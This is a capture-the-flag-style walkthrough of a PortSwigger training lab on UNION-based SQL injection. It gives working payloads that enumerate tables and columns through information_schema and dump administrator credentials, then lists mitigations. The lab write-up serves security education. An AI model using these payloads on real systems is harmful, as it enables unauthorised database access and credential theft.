# SQL Injection: Listing Database Contents (non-Oracle)

## Quick Links

**Jump to a section on this page:**

- [1. Find the injection point](#1-find-the-injection-point)
- [2. Determine the number of columns](#2-determine-the-number-of-columns)
- [3. List all tables](#3-list-all-tables)
- [4. List the columns of the users table](#4-list-the-columns-of-the-users-table)
- [5. Dump the credentials](#5-dump-the-credentials)
- [6. Log in as administrator](#6-log-in-as-administrator)
- [7. Key takeaways](#7-key-takeaways)

**Related:** [SQL Injection](../README.md)

---

Walkthrough of the PortSwigger Web Security Academy lab _"SQL injection attack, listing the database contents on non-Oracle databases"_. The target is a deliberately vulnerable training app (PostgreSQL backend).

**Goal:** find the users table via `information_schema`, dump the administrator credentials, and log in.

---

## 1. Find the injection point

The product category filter passes input straight into the query. Appending `'` to `?category=Gifts` breaks the SQL and errors out - *confirming injection*.

## 2. Determine the number of columns

Add `UNION SELECT` with *increasing null values* until the page renders normally. Two columns work:

```sql
?category=Gifts' UNION SELECT null,null--
```

## 3. List all tables

Query `information_schema.tables` to *enumerate every table* in the database:

```sql
?category=Gifts' UNION SELECT table_name,null FROM information_schema.tables--
```

The output includes a randomized users table, e.g. `users_bgbxlr`.

## 4. List the columns of the users table

```sql
?category=Gifts' UNION SELECT column_name,null FROM information_schema.columns WHERE table_name='users_bgbxlr'--
```

Returns randomized column names, e.g. `username_mjjxpb` and `password_mvtazi`.

## 5. Dump the credentials

Select both columns from the users table:

```sql
?category=Gifts' UNION SELECT username_mjjxpb,password_mvtazi FROM users_bgbxlr--
```

The page lists each username with its cleartext password, including `administrator`.

## 6. Log in as administrator

Use the recovered credentials on the login page - the lab is marked solved.

---

## 7. Key takeaways

- `information_schema.tables` / `information_schema.columns` are the standard discovery path on MySQL, PostgreSQL, and MSSQL (Oracle uses `all_tables` / `all_tab_columns` instead).
- Column count and data types must match for a `UNION` injection to render.
- Table and column names are randomized per lab instance - always enumerate rather than guess.
- **Mitigation:** parameterized queries / prepared statements, least-privilege DB accounts, and hashed passwords.
